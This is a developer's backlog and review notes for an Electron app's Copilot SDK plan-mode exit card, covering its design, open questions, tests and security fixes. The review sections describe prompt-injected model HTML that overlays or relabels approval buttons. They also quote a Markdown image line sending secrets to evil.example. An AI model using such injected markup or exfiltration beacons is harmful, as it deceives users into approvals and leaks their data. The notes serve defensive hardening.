# Plan-mode exit requests on the SDK path: deferred findings

Branch `feat/sdk-plan-exit`, on `feat/sdk-backend` (3730f13). Task 4.5 of
`docs/superpowers/plans/2026-12-02-acp-to-sdk-migration.md`: the plan-mode exit request card (V8), "if plan mode
stays in the Mode select". It does: `MODES` in `electron/backend/sdk-config.mjs` (~13) has `plan` ("Plan"), and
without a handler the model is never offered `exit_plan_mode` (design 4.1 **[run]**), so a session set to Plan could
not leave plan mode by itself. The flow is design section 5.2 (`docs/superpowers/specs/2026-12-03-acp-to-sdk-design.md`).

What was built:
- `electron/backend/sdk-plan-exit.mjs` (pure): `planExitCard`, `decisionFor`, `CANCELLED` (`{ approved: false }`).
  Shared pure parts: `feedbackText` (`sdk-permissions.mjs` ~97, also used by `resultFor`), `askToolCall` and `texts`
  (`sdk-questions.mjs` ~20 to ~28, also used by `questionCard`).
- `electron/backend/sdk-backend.mjs`: the questions' machinery of task 4.4 is now one machinery for what the agent
  asks (`ASKS` ~135, `ASK_EVENTS` ~140, `#asks`, `#ask` ~351, `#showAsk`, `#settleAsk`, `#cancelAsks` ~387,
  `#answerStopped`, `#askEvent` ~414, `#answerAsk`, `#pending`); `_exitPlanMode` (~339), `answerPlanExit` (~949),
  `pendingPlanExits` (~477), the events `planExit` and `planExitDone`; `handleCalls` (~1719) gives the handlers at
  every create, resume and recreate. A root `exit_plan_mode.completed` with `approved: true` reads the config options
  again (`#askEvent`).
- `electron/backend/sdk-options.mjs` (`sessionOptions` ~24): `onExitPlanMode` becomes
  `interaction.onExitPlanModeRequest`. `electron/backend/sdk-events.mjs`: the `planExit` signal of
  `exit_plan_mode.requested` and `.completed`, also a sub-agent's (`ANYONE` ~64).
- `electron/permission-route.mjs`: `routePlanExit`, `KEEPER_PLAN_EXIT_ANSWER` (~15). `electron/main.mjs`:
  `waitsForUser` (~432, read by `keeperFacts`, the delete and `broker:status`), the `planExit` and `planExitDone`
  handlers in `attach` (~602), `planExit:answer` (~1952). `electron/preload.cjs`: `answerPlanExit`, `onPlanExit`,
  `onPlanExitDone`.
- `electron/renderer/plan-exit-card.js` (pure) and `planExit()` / `planExitDone()` in `renderer/app.js` (~2677,
  ~2775); `asking` in `toolBoundary` (~2404) counts a plan card; `comms-text.js` names "a plan to approve"; styles in
  `style.css` (`.perm.plan-exit`).
- The double: the fake SDK answers `exitPlanMode.request` (client.js's checks and words, `{ approved: true }` without
  a handler) and sends `interaction.requestExitPlanMode`; the scripted runtime's `{ planExit }` step (`exitPlan`
  ~876, `endPlanExits` ~588, `changeMode` ~602, `PLAN_EXIT_MODES` ~598) and its record of every decision
  (`scripted-runtime.json` `answers`). A scenario for the UI check: `electron/test/fixtures/scenarios/plan-exit-scenario.mjs`.

**One run had a request; no run approved one.** The probe run `20261202-234341` (fixture `plan-mode`) answered the
request with a refusal and feedback. Everything about an approval (the mode change, its event, the tool's result) is
from the SDK 2.0.1 types and code, and the double's behaviour is a guess where the header of `scripted-runtime.mjs`
says so. The live smoke test (3.32) makes no model request; every request needs a model turn in plan mode (a premium
request on the Copilot Pro account).

## A. Worth doing first

### A1. Measure an approval on the real runtime (needs a paid turn)

What no run has shown:
- whether the runtime changes the mode after `{ approved: true, selectedAction }` and says so with
  `session.mode_changed`, and in which order with `exit_plan_mode.completed` and the tool's completion (the backend
  reads the config options at the completed event and on `session.mode_changed`; if the mode changes after the first
  read and no event comes, the Mode select keeps showing Plan: A4);
- which mode each action leads to: `exit_only` (the double: `interactive`), `autopilot_fleet` (the double:
  `autopilot`; the Mode select has no value of its own for it), and `{ approved: true }` without an action;
- the tool's result for an approval and for a refusal without words (the double's words are guesses);
- whether the runtime checks `selectedAction` against `actions`, and whether it reads `feedback` on an approval;
- the order of `exit_plan_mode.requested` and the `exitPlanMode.request` request (the card names its tool call and
  owner only when the event comes first; the run's event came at the tool's start, the request's time was not
  logged);
- whether a sub-agent can call `exit_plan_mode`, and its envelope `agentId`;
- what the runtime does with a request still waiting at `abort()` and at `interruptMainTurn()` (the double sends
  `exit_plan_mode.completed { requestId }` and plays nothing more), and with a decision that comes after the abort;
- what the model does with the cancel answer and with the keeper's words (A2).

Proposal: three opt-in runs of the live turns test the owner agreed to (2026-12-04), each in a session set to plan
mode with the probe's prompt ("Plan how to create a file hello.txt … Then ask to leave plan mode"): one approved with
`interactive`, one with `exit_only`, one stopped while the request waits. Read `mode.get()` after each, keep the raw
events as fixtures (`electron/test/fixtures/sdk/events/`), then pin the double's guesses (`PLAN_EXIT_MODES`, the
approval words, the end at a Stop) to what was measured and remove the "a guess" notes.

### A2. The cancel answer

Analysis: `ExitPlanModeResult` has no cancel. A Stop, the close, the runtime's end, Copilot's own end and a dismissed
card (the end of a turn that left a sub-agent's card, a mid-turn switch, a dead session) all answer `{ approved:
false }`: the plan is kept, as a refusal without words. For a Stop, the close and the end nobody reads it. For a
dismissed card the model may read "not approved" as "change the plan" and ask again with another plan, where the user
only went away.

Proposal: for a dismissal that is not a Stop, words such as "The user has not decided. Stay in plan mode and wait
for the user." (`feedback`); decide after A1 shows what the model does with each.

### A3. A plan card is lost when the window reloads

Analysis: as the question cards (backlog `2026-12-04-sdk-user-input-deferred.md`, A3): main resends only reopen and
link cards. The turn waits for the decision, `pendingPlanExits > 0` keeps the keeper's "busy" on, and only a Stop
frees the session.

Proposal: the one of the questions' A3, for both kinds: main keeps the open cards per session (`question` and
`planExit` events, removed at their done events, at an answer the handle took and at the session's end) and resends
them in the "already open" branch of `resumeSession`; the view ignores a `reqId` it shows already.

### A4. The Mode select after an approval rests on one read or one event

Analysis: the select follows `session.mode_changed` (the config signal) and the read at the approved
`exit_plan_mode.completed` (`#askEvent`). If the runtime changes the mode after that read and sends no event, the
select shows Plan while Copilot runs in Agent mode, until the next config read (another select's change, a reopen).
`session.idle` carries `mode` **[run]** (fixture `plan-mode`), and `assistant.turn_start` carries `agentMode`.

Proposal: after A1, if the event does not come, let `observe` (`sdk-config.mjs`) take the mode from a root
`session.idle { mode }` (and rebuild the options when it differs), or read the options once more at the turn's end
after an approval.

## B. Window and wording

- **B1. Wording** not checked by a UI check yet: "Copilot wants to leave plan mode", the buttons ("Implement in Agent
  mode", "Implement on Autopilot", "Implement on Autopilot, in parallel", "Leave plan mode only", "Approve: <action>",
  "Approve") and their tooltips, "Keep planning with feedback…", the field's placeholder "What should change? Copilot
  reads this. Enter sends, Esc goes back", "Keep planning", "Back", the status line "Copilot asks to leave plan
  mode…", the done lines ("→ <button>", "→ Keep planning with feedback: <words>", "→ Keep planning", "→ cancelled",
  "→ no longer asked"), the notification "A delegated session asks to leave plan mode", the corner's "a plan to
  approve", and the keeper's words in `KEEPER_PLAN_EXIT_ANSWER` (permission-route.mjs ~15).
- **B2. The summary is plain text.** In the run it was Markdown ("- Create `hello.txt` …"), so the card shows the
  dashes and backticks. Rendering it with `md()` as the plan would read better; it was kept plain as the question
  card's text is.
- **B3. The plan box** renders Markdown with `md()` (marked, then DOMPurify with `model-html.js`'s options) as a
  reply is: links work as in a reply, code blocks get the copy button, a table scrolls. Markdown images stay empty
  placeholders (`img-ref`): a reply's thumbnails are made when the reply ends (`imageRefs`, called by `finishReply`),
  which a card never does (confirmed by the review). Proposal: call `this.imageRefs(plan)` in `planExit()` after
  `linkify` (the plan is rendered once, not streamed); thumbnails go through main's `images:load` as a reply's do.
  A long plan scrolls at 320 px.
- **B4. No "Approve" when actions are offered.** An approval picks one of the offered actions; `{ approved: true }`
  alone is taken only for a request that offers none. `autoApproveEdits` (the RPC path's `handlePendingExitPlanMode`)
  is not offered: the handler's result has no such field.
- **B5. The recommended action is the primary button, not the first**: the buttons keep the request's order
  (`autopilot` first in the run). Enter on the card itself does nothing; Tab reaches the buttons.
- **B6. A card without an owner** (the request before its `exit_plan_mode.requested`): as the questions' B3, the
  card has `toolCall: { toolCallId: null }`, no tool group shows the wait, and a sub-agent's request counts as the
  main agent's: a turn end that is not a Stop dismisses it with `{ approved: false }` (A2) while the sub-agent
  waits. Depends on A1. The case the review found, a request and its event that both came while the handle held
  its events (before `start()`, during an open's replay), is fixed: the held event gives its tool call and owner to
  the held card (`#askEvent`, sdk-backend.mjs ~424; both kinds). Left: the request live before its event.
- **B7. Switching to a session with an open plan card** puts the focus in the composer (the questions' B6).

## C. Small behaviour

- **C1. The config read at an approved `exit_plan_mode.completed`** also runs for an approval another client made,
  and for every approved completion of the root: one extra read (`#refresh`, coalesced) per approval. A sub-agent's
  approval reads nothing.
- **C2. The keeper's refusal goes before the keeper's Stop**, as a question's (the questions' C2): the model may act
  on the words in the `queue.clear` round trip.
- **C3. A request Copilot drops without `exit_plan_mode.completed`** stays open until a Stop, the close or the end;
  `pendingPlanExits` keeps the keeper's "busy" on. Same as a question and a permission request.
- **C4. `#asked`** (sdk-backend.mjs, `ASKED_MAX` ~128) now keeps up to 32 `.requested` events of both kinds whose
  request never came; they go at the end only. A `user_input.completed` cannot end a plan exit of the same id, nor
  the other way round (`#askEvent` checks the kind).
- **C5. `decisionContext` is not sent** (the questions' C8): label permissions, questions and plan reviews together
  if assisted mode needs it.
- **C6. An approval carries no words**, though `ExitPlanModeResult` allows `feedback` with `approved: true`
  (`decisionFor` drops it; the card has no field for it).
- **C7. A `requestId` already in use** gets an id of its own (`plan-exit-<uuid>`); Copilot's end for that `requestId`
  then ends the first request, not the second. Only if the runtime reused ids.

## D. Tests and housekeeping

- **D1. UI check to add after 3.31 lands** (`scripts/ui-check/*` belongs to task 3.31 now). On the SDK double with
  `electron/test/fixtures/scenarios/plan-exit-scenario.mjs` (every prompt asks to leave plan mode with the run's
  actions, a two-line summary and a three-step plan in Markdown, then answers "Plan step done (n)."):
  1. Set the Mode select to Plan and send a prompt: a card "Copilot wants to leave plan mode" with the summary, the
     plan rendered (a heading, a numbered list), the buttons "Implement on Autopilot", "Implement in Agent mode"
     (primary), "Leave plan mode only" and "Keep planning with feedback…"; the status line says "Copilot asks to leave
     plan mode…"; the Communication panel's corner badge names "a plan to approve"; the card has the focus (Esc on it
     would stop).
  2. Click "Implement in Agent mode": the card shows "→ Implement in Agent mode", **the Mode select shows Agent**,
     the reply "Plan step done (1)." follows, and the runtime's record (`scripted-runtime.json` `answers`) has
     `{ approved: true, selectedAction: "interactive" }`.
  3. Set Plan again, send, click "Keep planning with feedback…", type words, press Enter: "→ Keep planning with
     feedback: <words>", **the tool's result shows "Plan not approved. User feedback: <words> … try again."**, the
     Mode select stays Plan, and the record has `{ approved: false, feedback: "<words>" }`. Esc in the field with
     words clears them; Esc on the empty field goes back to the buttons.
  4. Send again, press Stop while the card is open: **the card shows "→ cancelled"**, the turn ends cancelled, no
     "Plan step done" follows, the Mode select stays Plan, and the record has `{ approved: false }`.
  Pin the wording of B1 there.
- **D2. No DOM test of the card.** The renderer has no DOM harness: the pure part is tested in
  `plan-exit-card.test.mjs`, main's wiring and the window's subscriptions by text in `main-sdk-backend.test.mjs`, and
  the card's wiring in `app.js` by text in `plan-exit-card.test.mjs` (`_dismiss` cancels, `planExitDone()` takes the
  card away, the plan is the only `innerHTML` and goes through `md()`, the focus, Esc, the script order in
  `index.html`). The card's behaviour in a window waits for D1.
- **D3. The double's guesses** (header of `scripted-runtime.mjs`, `{ planExit }`): `PLAN_EXIT_MODES`, the approval
  words ("Plan approved. …", "✅ Plan approved"), the words of a refusal without feedback, "Failed to get plan
  approval: <why>" with code `failure`, `exit_plan_mode.completed { requestId }` at a Stop and an interrupt, the
  `session.mode_changed` after `exit_plan_mode.completed` and before the tool's completion. Measured and pinned: the
  tool's name, arguments and title, the request's fields, the refusal-with-feedback words, no tool without a handler.
  The step does not check that the session is in plan mode. The fake SDK sends `interaction` only when the options
  have it, and `requestExitPlanMode` only when the handler is given; the real SDK always sends both flags (D3 of the
  questions' backlog).
- **D4. Not run**: the Electron app (no UI check, D1), macOS and Linux; the tests ran on Windows 11 ARM64 only. No
  model request was made.
- **D5. Housekeeping done here**: the questions' machinery in `sdk-backend.mjs` serves both kinds (the 4.4 tests pass
  unchanged except the recorded `interaction` flags, which now include `requestExitPlanMode`); main's text tests read
  `waitsForUser`; `question-card.test.mjs` reads the `asking` rule with plan cards; `from-update.test.mjs` knows the
  `planExit` step (`PLAYED`), which the ACP agent does not play (`plan-exit-scenario.mjs` is for the SDK double only).

## Review (Opus 5.5, high, 2026-12-04)

Verdict: no must-fix. Verified by the review: the `ASKS` refactor changes no 4.4 behaviour (the Stop's order, the
gate, the kind check, the cancel shapes at the close and the runtime's end, `pendingQuestions`); `decisionFor` takes
exactly what `ExitPlanModeResult` allows; the keeper refusal and `waitsForUser`; a sub-agent's card is kept at a turn
end that is not a Stop, as 4.4's. Its 23 seeded faults were all caught.

Fixed after it:
- **Model-written HTML (should fix, security, older than this branch).** `md()` (app.js) used DOMPurify 3.4.17 with
  its defaults for every agent reply, and now for the plan: they keep `<style>` (when not the first element), the
  `style` attribute, form controls, `<label for>`, `id`, an open `<dialog>`, `svg`, and a raw `<img src="https://…">`
  (the CSP allows https images). A plan or a reply written under a prompt injection could restyle the card's buttons
  ("Implement on Autopilot" reading "Keep planning"), lay a `pointer-events: none` box over them, toggle a setting
  through a label pointed at its checkbox, shadow `#prompt-dialog`, or send data to a server as it renders. The new
  pure `renderer/model-html.js` gives `md()` its options: those elements and attributes are forbidden (design 5.2,
  "Model-written HTML", has the lists), a caller's lists add to them (`file-preview.js` keeps its stricter ones), and
  marked's image placeholder moved there (`imageRef`). Every `md()` caller gets it: replies (`renderRun`), the plan
  card, a scheduled run's details (`schedule-run.js`, through `AppUi.md`) and the file preview. The plan file panel
  and the Communication panel set text only. Markdown images are unchanged (they never were an `<img>`). Tests:
  `model-html.test.mjs` (the options; DOMPurify's default tag list read from the installed copy, so a new default
  tag fails until reviewed; marked's placeholder; app.js uses the options; every `innerHTML` in the window is `md()`
  or highlight.js). No DOM library is installed, so DOMPurify does not run in the unit tests: a one-off script ran
  the real DOMPurify and marked in a hidden Electron 45 window on 15 cases (each attack above removed; Markdown
  images, code blocks, links with `target`, tables, `<details>` unchanged; the file preview's options give the same
  output on them). Seeded faults: 16, all caught.
- **A held request without its tool call and owner** (B6): fixed for both kinds; two tests in
  `sdk-backend-orders.test.mjs`, seeded faults 2 of 2 caught (a third, a guard for a card already shown, could not
  be caught: the card that went was a copy, so the guard was dropped).

Open from it:
- B3 (images in the plan box, confirmed) and B6 (a request live before its event).
- ~~What `md()` still lets through: `class` … `tabindex`, `popover`, ARIA attributes~~. Corrected by the re-review
  below: a borrowed `class` was not cosmetic but an overlay over the card's buttons (must fix), and a Markdown image
  of a finished reply fetched its https URL with no click (must fix). Both fixed, with `tabindex`, `role` and ARIA.
- Not verified: the window itself after the `md()` change (no UI check ran; a short re-review of the change
  follows); replies with raw HTML in real sessions that relied on inline styles now render without them.

## Re-review of the `md()` change (Opus 5.5, high, 2026-12-04)

The re-review ran the real `index.html` (CSP, `style.css`, marked 18.1.2, DOMPurify 3.4.17, `model-html.js`,
`AppUi.md`) in a hidden Electron window on 32 cases and a layout probe (its harness: the session scratchpad's
`rereview-md/`). Checked out: every forbidden tag and attribute is gone; DOMPurify's defaults strip `javascript:`,
`data:` and `vbscript:` links and the handlers; the mutation-XSS classics are inert; no clobbering of `api`, `AppUi`,
`ModelHtml` or `document.*`; the only HTML sinks are the `md()` calls and highlight.js output.

Fixed after it (second fix round, after merging `feat/sdk-backend` 55b1849):
- **A borrowed class covered the card's buttons (must fix).** Measured at 1188×839: a plan with
  `<div class="fp-confirm">…</div>` covered the whole window (`.fp-confirm`, style.css), so "Implement on
  Autopilot", "Keep planning with feedback…" and the composer were under it; `<div class="toast">Keep planning
  (recommended)</div>` (fixed, z-index 1100, `pointer-events: none`) lay over "Implement on Autopilot" with the clicks
  passing through; in a reply `toast toast-bottom` floated over the composer. Now `ModelHtml.attributeHook` (app.js's
  only DOMPurify hook; md() is the window's only sanitize call) keeps a class only through `classFilter`:
  `language-[\w+#.-]+` on `CODE` (marked's fenced code; highlight.js never runs on md() output) and `img-ref` on
  `SPAN` (the image placeholder). It also keeps `data-*` only as the placeholder's `data-src` and `data-alt` (a
  `<span data-path>` opened a file through `bindLinks`), and the link `file:` rule moved into it. Rerun of the
  harness: no class survives, `elementFromPoint` at both buttons hits the buttons.
- **A Markdown image sent data out when a reply finished (must fix).** `imageRefs` → `thumb` → `loadImage` set
  `<img src="https://…">` and the CSP allowed `img-src https:`: `![x](https://evil.example/?d=<secret>)` at the end of
  an injected reply fetched with no click, as did a hand-written `<span class="img-ref" data-src="https://…">`. Now
  `UiState.imageSource` sorts a source into `inline` (a raster `data:` URL), `web` (`http(s):`) and `file`; a web
  image is a chip "🖼 Open <name> in the browser" that opens it through `open:link` on a click (the browser shows the
  address), never loaded by the window. Chosen over a load through main into a data URL: no new network code in main
  (redirects, size, type, proxy, timeouts) and the click shows where it goes. The CSP is now `img-src data:` (`blob:`
  was unused; every image the window shows is a data URL; main sets no CSP header). Rerun: the probe's direct
  `<img src="https://…">` is blocked by the CSP and no request leaves the window (the reviewer's run had one).
- **Task lists lost their boxes (should fix).** marked's `<input type=checkbox disabled>` is forbidden; its
  `checkbox` renderer is now `ModelHtml.checkbox`: "☐ " or "☑ " as text (tight and loose lists).
- **Item 4, the cheap part:** `tabindex` (a positive one took the Tab order), `role` and every ARIA attribute
  (`ALLOW_ARIA_ATTR: false`: `role="button" aria-label="Implement"` fooled a screen reader), `<font>`, `bgcolor`,
  `<marquee>`, `<blink>`, `<meter>` and `<progress>` (lookalike widgets in the flow) are forbidden too; the unit test's
  reviewed list of DOMPurify's default tags is updated.
- Tests: `model-html.test.mjs` (classFilter, attributeHook on DOMPurify's hook events, the checkbox renderer with
  marked, the CSP, `loadImage`'s and `thumb`'s web branch, one hook in app.js and no sanitize elsewhere),
  `ui-state.test.mjs` (`imageSource`). Seeded faults: 19, all caught. The design's "Model-written HTML" and "Web
  images" paragraphs (5.2) say what md() and the window do; the 2026-11-04 image design notes the CSP change.

Open from it:
- **R1. Web images are never shown inline.** Badges and diagrams in replies are chips now. If wanted, a click could
  load the image through main into a data URL (as `images:load` does for files, with a size cap, a type sniffed
  from the bytes, no redirects to private addresses) and show the thumbnail in place.
- **R2. Kept and judged harmless:** `popover`, `hidden`, `inert`, `draggable`, `title` (no control can open a popover;
  hidden and inert act on the element itself); `<map><area href>` (inert without an `<img usemap>`); `<canvas>`,
  `<template>`, `<slot>` (draw or show nothing by themselves); `name` on links (DOMPurify's `SANITIZE_DOM` keeps
  `document.*` from being clobbered; the re-review checked the app's globals).
- **R3. A model-written `.img-ref` span** is still a thumbnail when the reply ends, as a Markdown image is: a local
  file inside the session folder is shown, one outside needs a click, a web one is a chip. Same power as `![x](…)`.
- **R4. Chrome reports "Executing inline event handler violates … script-src 'self'"** for three of the harness's
  cases (`<details open ontoggle>`, two mutation-XSS cases) while DOMPurify parses them: the CSP blocks the handler,
  and the sanitized output has none. Seen in the reviewer's run as well.
- **D6. The hidden-window harness is not committed.** A proposal: an opt-in test like the live ones (e.g.
  `COPILOT_WINDOW_TEST=1`), `electron/test/window-md.test.mjs` starting `electron.exe` on a fixture `main.cjs` that
  loads `renderer/index.html` with a stub `api` preload, renders the cases through `AppUi.md`, runs the layout probe
  and fails on a forbidden element, a surviving class, a request that leaves the window or a button covered at its
  centre. It needs a display (not headless CI) and about 5 s.

## Second re-review of the `md()` change (Opus 5.5, high, 2026-12-04)

The reviewer reran the hidden-window harness on 27163a4 (its 32 cases, the layout probe and new groups): the three
findings are fixed, nothing new to fix. Checked: class borrowing closed (mixed classes keep only `language-*` on
`CODE` and `img-ref` on `SPAN`; `elementFromPoint` hits the real buttons); `data-path`/`data-act`, `aria-*`, `role`,
`tabindex` removed; no request reached `webRequest`, an app-built `<img src=https://...>` is blocked by `img-src data:`;
`UiState.imageSource` gives `inline` only to raster data URLs (an SVG data URL is `file`, which main refuses as "not a
local file"); main's `resolveTarget` refuses UNC and every disguised network path (`\\host`, `//host`,
`file://host`, `\\?\UNC`, `%5C%5C`, ...) before touching it; `open:link` passes only `https?:` and `mailto:`; nothing
else relied on `img-src https:` (pasted images are data URLs, the viewer reuses thumbnail sources, no CSS `url(`).

- **Fixed by the coordinator:** a web image's chip passed the untrimmed `src` to `openLink` (`app.js` `thumb`, the
  `r.web` branch): a hand-written `data-src=" https://x"` showed an error instead of opening the browser. Now
  `src.trim()`.
- **R5. Very large images (backlog).** A 332 KB data-URL PNG of 16000x16000 pixels decodes at full size in a
  thumbnail (the renderer grew from 118 MB to 455 MB and lived); an 8 MB data URL in Markdown makes marked throw
  "Maximum call stack size exceeded" in the renderer, which breaks that `renderRun` pass. A model can hardly write
  that much base64; a local image file up to 20 MB (`images:load`, `MAX_PREVIEW_BYTES`) is the likelier way in.
  Proposal: limit an image's pixel count before showing it (`createImageBitmap` or a size check), and catch errors
  around `md()` so a reply that cannot be rendered shows as text.
- **R6. Mapped network drives after a click (backlog, older behaviour).** `images:load` with `clicked` reads a
  drive letter mapped to a share (`Z:\x.png`) over SMB with the user's own mapping (only the automatic path checks
  the roots). It leaks no credentials to an attacker's host; noted for completeness.
